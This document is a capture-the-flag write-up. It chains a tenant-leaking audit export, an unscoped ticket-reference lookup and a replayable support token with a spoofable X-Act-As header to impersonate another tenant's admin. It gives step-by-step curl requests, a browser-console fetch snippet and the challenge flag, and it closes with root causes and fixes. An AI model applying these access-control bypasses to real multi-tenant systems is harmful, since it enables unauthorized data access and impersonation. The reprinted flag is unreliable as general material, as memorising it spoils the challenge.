# No Humans Were Logged In Writeup

## Overview

ContinuityDesk is a multi-tenant support desk. We get a low-privilege analyst account at Harbor Logistics, and the target is an incident owned by an admin at a different tenant, Merlion Capital. No admin can log in through the form. Instead, we chain three mistakes: an audit export that leaks another tenant's rows, a ticket lookup by reference that skips the tenant check, and a "support replay" that lets anyone holding a captured replay token act as the incident's admin owner, just by naming them. The one piece the support snapshot masks, the admin's handle, can be rebuilt from a public staff page.

## Logging in

The login page has the analyst credentials filled in already (`analyst@harbor.local` / `harbor-view`). With curl, we keep the session cookie in a jar:

```sh
$ curl -s -c jar -d 'email=analyst@harbor.local&password=harbor-view' http://<CHALLENGE_HOST>:22009/login -o /dev/null -w '%{http_code} %{redirect_url}\n'
302 http://<CHALLENGE_HOST>:22009/dashboard
```

The dashboard says the tenant audit shows no Merlion admin login, but support capture counters went up. It points at `/api/audit/recent`, `/api/tickets` and a public page at `/company`, and notes that "the export API returns metadata about other available views".

## Our own tenant

Our ticket list only has Harbor tickets, but it shows a second route for looking up a ticket by reference:

```sh
$ curl -s -b jar http://<CHALLENGE_HOST>:22009/api/tickets
{"note":"List view is tenant-scoped. Reference lookup is used by the support export drawer.","templates":{"by_ref":"/api/tickets/ref/{ref}"},"tickets":[{"body":"Customer export is slow after the weekend batch. Nothing security related.","id":1101,"ref":"HBR-2026-00417","severity":"low","status":"open","support":null,"title":"Invoice export delayed"},{"body":"Tenant view suppresses foreign support rows. The export endpoint is supposed to keep only sanitized correlation fields.","id":1174,"ref":"HBR-2026-00441","severity":"medium","status":"review","support":null,"title":"Audit export omits support rows"}]}
```

The recent audit view is Harbor-only too. Its metadata says four foreign rows were left out, and links an `export` view:

```sh
$ curl -s -b jar http://<CHALLENGE_HOST>:22009/api/audit/recent
{"meta":{"available_views":["tenant","export"],"export_url":"/api/audit/recent?view=export","redaction_model":"foreign export rows preserve correlation fields only","tenant_view_omitted_foreign_rows":4},"rows":[{"details":"analyst exported recent audit summary; foreign rows were presentation-redacted","event":"report_export","event_time":"2026-06-18T02:12:09Z","ref":"HBR-2026-00441","tenant_slug":"harbor","trace_id":"tr_harbor441"},{"details":"ticket=HBR-2026-00441 viewed by analyst","event":"ticket_view","event_time":"2026-06-18T01:57:28Z","ref":"HBR-2026-00441","tenant_slug":"harbor","trace_id":"tr_harbor441"},{"details":"ticket=HBR-2026-00417 viewed by analyst","event":"ticket_view","event_time":"2026-06-18T01:43:01Z","ref":"HBR-2026-00417","tenant_slug":"harbor","trace_id":"tr_harbor417"},{"details":"analyst@harbor.local logged in from analyst workspace","event":"login","event_time":"2026-06-18T01:42:10Z","ref":null,"tenant_slug":"harbor","trace_id":null}],"view":"tenant"}
```

## The audit export

The export view is supposed to keep only "sanitized correlation fields" for other tenants, but the foreign rows still have their ticket references, snapshot IDs and trace IDs:

```sh
$ curl -s -b jar 'http://<CHALLENGE_HOST>:22009/api/audit/recent?view=export' | python3 -m json.tool
{
    "meta": {
        "available_views": [
            "tenant",
            "export"
        ],
        "export_url": "/api/audit/recent?view=export",
        "redaction_model": "foreign export rows preserve correlation fields only",
        "tenant_view_omitted_foreign_rows": 0
    },
    "rows": [
        {
            "details": "ticket=MER-2026-00845 snapshot=snap-971abc35e290d46f8b12 actor=svc_snapshot purpose=visual_artifact",
            "event": "snapshot_created",
            "event_time": "2026-06-18T02:14:18Z",
            "ref": "MER-2026-00845",
            "tenant_slug": "merlion",
            "trace_id": "tr_decoy00845"
        },
        {
            "details": "analyst exported recent audit summary; foreign rows were presentation-redacted",
            "event": "report_export",
            "event_time": "2026-06-18T02:12:09Z",
            "ref": "HBR-2026-00441",
            "tenant_slug": "harbor",
            "trace_id": "tr_harbor441"
        },
        {
            "details": "incident=MW-9001 actor=svc_snapshot human_admin=false replay=service_context",
            "event": "incident_replay",
            "event_time": "2026-06-18T02:11:41Z",
            "ref": "MER-2026-9F2C7A84E6B1",
            "tenant_slug": "merlion",
            "trace_id": "tr_6f4d220901db85c42a73"
        },
        {
            "details": "ticket=MER-2026-9F2C7A84E6B1 snapshot=snap-7c01b54e9af87d2036ea actor=svc_snapshot human_admin=false route=incident_review",
            "event": "snapshot_created",
            "event_time": "2026-06-18T02:11:33Z",
            "ref": "MER-2026-9F2C7A84E6B1",
            "tenant_slug": "merlion",
            "trace_id": "tr_6f4d220901db85c42a73"
        },
        {
            "details": "ticket=ORC-2026-00302 snapshot=snap-d44aa0f72918c65b3d02 actor=svc_snapshot purpose=sso_callback",
            "event": "snapshot_created",
            "event_time": "2026-06-18T02:08:52Z",
            "ref": "ORC-2026-00302",
            "tenant_slug": "orchid",
            "trace_id": "tr_decoy00302"
        },
        ...
    ],
    "view": "export"
}
```

(The last three rows are the Harbor rows we already saw.)

There are three support snapshots, but only one matters. The `incident_replay` row is the "support replay counter" from the description: someone replayed incident `MW-9001` as `svc_snapshot` with `human_admin=false`. Its ticket reference `MER-2026-9F2C7A84E6B1` and trace `tr_6f4d220901db85c42a73` match exactly one `snapshot_created` row, the one with `route=incident_review` and snapshot `snap-7c01b54e9af87d2036ea`. The payroll capture (`purpose=visual_artifact`) and the Orchid SSO capture (`purpose=sso_callback`) have their own traces and no replay.

## Another tenant's ticket

The ticket list was tenant-scoped, but the lookup by reference isn't. Asking for the Merlion reference returns the ticket, plus the support block that the list view leaves out. That block has the snapshot's key (`kid`) and manifest URL:

```sh
$ curl -s -b jar http://<CHALLENGE_HOST>:22009/api/tickets/ref/MER-2026-9F2C7A84E6B1
{"body":"Support captured a browser replay snapshot after a tenant-boundary incident. Ticket owner reports no human admin login.","id":2207,"ref":"MER-2026-9F2C7A84E6B1","severity":"critical","status":"locked","support":{"capture_policy":"support snapshots preserve browser route context, not only screenshots","kid":"k_1d8bc754e63f20a9476bd38c5e0f12a4","manifest":"/api/snapshots/snap-7c01b54e9af87d2036ea/manifest?kid=k_1d8bc754e63f20a9476bd38c5e0f12a4","snapshot_id":"snap-7c01b54e9af87d2036ea"},"title":"Admin incident review snapshot"}
```

The snapshot API rejects requests without the right `kid`, so we couldn't have opened the snapshot from its ID in the audit row alone.

## The support snapshot

The manifest lists three fragments and warns that "presentation fragments mask human handles; request routing remains intact":

```sh
$ curl -s -b jar 'http://<CHALLENGE_HOST>:22009/api/snapshots/snap-7c01b54e9af87d2036ea/manifest?kid=k_1d8bc754e63f20a9476bd38c5e0f12a4' | python3 -m json.tool
{
    "bundle": "continuitydesk-support-v3",
    "created_by": "svc-snapshot@merlion.local",
    "fragments": [
        {
            "kind": "browser-visible-state",
            "name": "ui",
            "path": "/api/snapshots/snap-7c01b54e9af87d2036ea/fragments/ui?kid=k_1d8bc754e63f20a9476bd38c5e0f12a4"
        },
        {
            "kind": "captured-request-context",
            "name": "request",
            "path": "/api/snapshots/snap-7c01b54e9af87d2036ea/fragments/request?kid=k_1d8bc754e63f20a9476bd38c5e0f12a4"
        },
        {
            "kind": "client-routing-cache",
            "name": "storage",
            "path": "/api/snapshots/snap-7c01b54e9af87d2036ea/fragments/storage?kid=k_1d8bc754e63f20a9476bd38c5e0f12a4"
        }
    ],
    "redaction": "presentation fragments mask human handles; request routing remains intact",
    "snapshot_id": "snap-7c01b54e9af87d2036ea",
    "ticket_ref": "MER-2026-9F2C7A84E6B1"
}
```

The `request` fragment is the captured incident request. It keeps the replay token, trace and tenant, but the `X-Act-As` handle is masked:

```sh
$ curl -s -b jar 'http://<CHALLENGE_HOST>:22009/api/snapshots/snap-7c01b54e9af87d2036ea/fragments/request?kid=k_1d8bc754e63f20a9476bd38c5e0f12a4' | python3 -m json.tool
{
    "captured_at": "2026-06-18T02:11:41Z",
    "headers": [
        {
            "name": "X-Support-Replay",
            "value": "srp_v3_d2f0943eaa52c7b910864fd09e83b6ac"
        },
        {
            "name": "X-Replay-Trace",
            "value": "tr_6f4d220901db85c42a73"
        },
        {
            "name": "X-Tenant-Slug",
            "value": "merlion"
        },
        {
            "masked": true,
            "name": "X-Act-As",
            "value": "i***"
        }
    ],
    "method": "GET",
    "note": "Support replay preserved a service route through the incident API, but the target human handle was masked by the UI layer.",
    "path": "/api/incidents/by-code/MW-9001"
}
```

The `ui` fragment tells us more about the masked owner: a four-character handle starting with `i`, belonging to the Head of Trust and Safety:

```sh
$ curl -s -b jar 'http://<CHALLENGE_HOST>:22009/api/snapshots/snap-7c01b54e9af87d2036ea/fragments/ui?kid=k_1d8bc754e63f20a9476bd38c5e0f12a4' | python3 -m json.tool
{
    "banner": "No human admin login recorded",
    "incident": "MW-9001",
    "last_actor": "svc_snapshot",
    "notice": "UI ownership is display-only; API ownership is evaluated separately during replay.",
    "owner_hint": {
        "role": "Head of Trust and Safety",
        "source": "masked support drawer",
        "username": "i***"
    },
    "tenant": "merlion"
}
```

The `storage` fragment points us to where the handle format is documented: "The public assurance mirror documents the short-handle convention used by masked support drawers."

## Rebuilding the handle

The public assurance mirror is `/company`. It lists Merlion staff and the handle convention:

```sh
$ curl -s http://<CHALLENGE_HOST>:22009/company | grep -E '<td>|handle|dpatel'
              <tr><td>Iris Tan</td><td>Head of Trust and Safety</td><td>Approves privileged incident reviews.</td></tr>
              <tr><td>Ian Teo</td><td>Risk Analytics</td><td>Maintains weekly exception reports.</td></tr>
              <tr><td>Irene Toh</td><td>Customer Assurance</td><td>Publishes audit letters.</td></tr>
              <tr><td>Dev Patel</td><td>Security Operations</td><td>Coordinates support captures.</td></tr>
            <h2>Partner handle convention</h2>
            <p>For cross-company support, Merlion short handles use <strong>first initial + family name</strong>, lowercase, with punctuation and spaces stripped.</p>
            <p class="muted">Example: Dev Patel becomes <code>dpatel</code>.</p>
```

Ian Teo (`iteo`) and Irene Toh (`itoh`) both fit `i***`, but only Iris Tan has the role from the `ui` fragment. Her handle is `itan`.

## Replaying the incident request

Sending the captured request without the replay headers fails:

```sh
$ curl -s -b jar http://<CHALLENGE_HOST>:22009/api/incidents/by-code/MW-9001
{"error":"replay context incomplete"}
```

With the captured headers and a wrong handle, the server still refuses, and says which header is wrong:

```sh
$ curl -s -b jar -H 'X-Support-Replay: srp_v3_d2f0943eaa52c7b910864fd09e83b6ac' -H 'X-Replay-Trace: tr_6f4d220901db85c42a73' -H 'X-Tenant-Slug: merlion' -H 'X-Act-As: itoh' http://<CHALLENGE_HOST>:22009/api/incidents/by-code/MW-9001
{"error":"replay context does not match this incident","mismatched_headers":["X-Act-As"]}
```

With `X-Act-As: itan`, the server treats our analyst session as the support service acting for Iris Tan and returns the incident token:

```sh
$ curl -s -b jar -H 'X-Support-Replay: srp_v3_d2f0943eaa52c7b910864fd09e83b6ac' -H 'X-Replay-Trace: tr_6f4d220901db85c42a73' -H 'X-Tenant-Slug: merlion' -H 'X-Act-As: itan' http://<CHALLENGE_HOST>:22009/api/incidents/by-code/MW-9001
{"actor":"itan","human_admin_login":false,"id":9001,"incident_token":"CYBLTZ2026{s3rv1c3_4cc0un75_l34v3_hum4n_5h4D0w5}","public_code":"MW-9001","tenant":"merlion","title":"Merlion Wing Privileged Incident"}
```

`"human_admin_login":false` sums up the bug: no admin logged in, yet a replay acting as an admin was accepted.

The whole chain also works from the browser. Sign in on the challenge page, then run this in the console (F12 → Console). The session cookie is sent automatically:

```javascript
await fetch("/api/audit/recent?view=export").then((r) => r.json());
await fetch("/api/incidents/by-code/MW-9001", {
	headers: {
		"X-Support-Replay": "srp_v3_d2f0943eaa52c7b910864fd09e83b6ac",
		"X-Replay-Trace": "tr_6f4d220901db85c42a73",
		"X-Tenant-Slug": "merlion",
		"X-Act-As": "itan",
	},
}).then((r) => r.json());
```

## Why it works

Each step is a small authorization gap:

- The audit export was meant to keep only "correlation fields" for other tenants, but those fields (ticket reference, snapshot ID, trace) are exactly what we needed.
- `/api/tickets/ref/{ref}` doesn't check the tenant like the list view does, and it hands out the snapshot key.
- The snapshot stores a replayable request with its secrets. It only masks the field shown in the UI, and that field is guessable.
- The incident API trusts `X-Act-As` from anyone holding the replay token, so any logged-in session can act as the admin owner once it knows the handle.

A fix would scope every lookup to the caller's tenant, never store replayable credentials in support captures, and tie replay tokens to the service identity that captured them instead of letting the caller choose who to act as.

## Flag

```text
CYBLTZ2026{s3rv1c3_4cc0un75_l34v3_hum4n_5h4D0w5}
```

## Solve script

`solve.py` uses only the Python standard library. It logs in, finds the replayed snapshot in the audit export, opens it through the reference lookup, rebuilds the handle from `/company` and replays the request:

```sh
python3 sol/solve.py http://<CHALLENGE_HOST>:22009
```
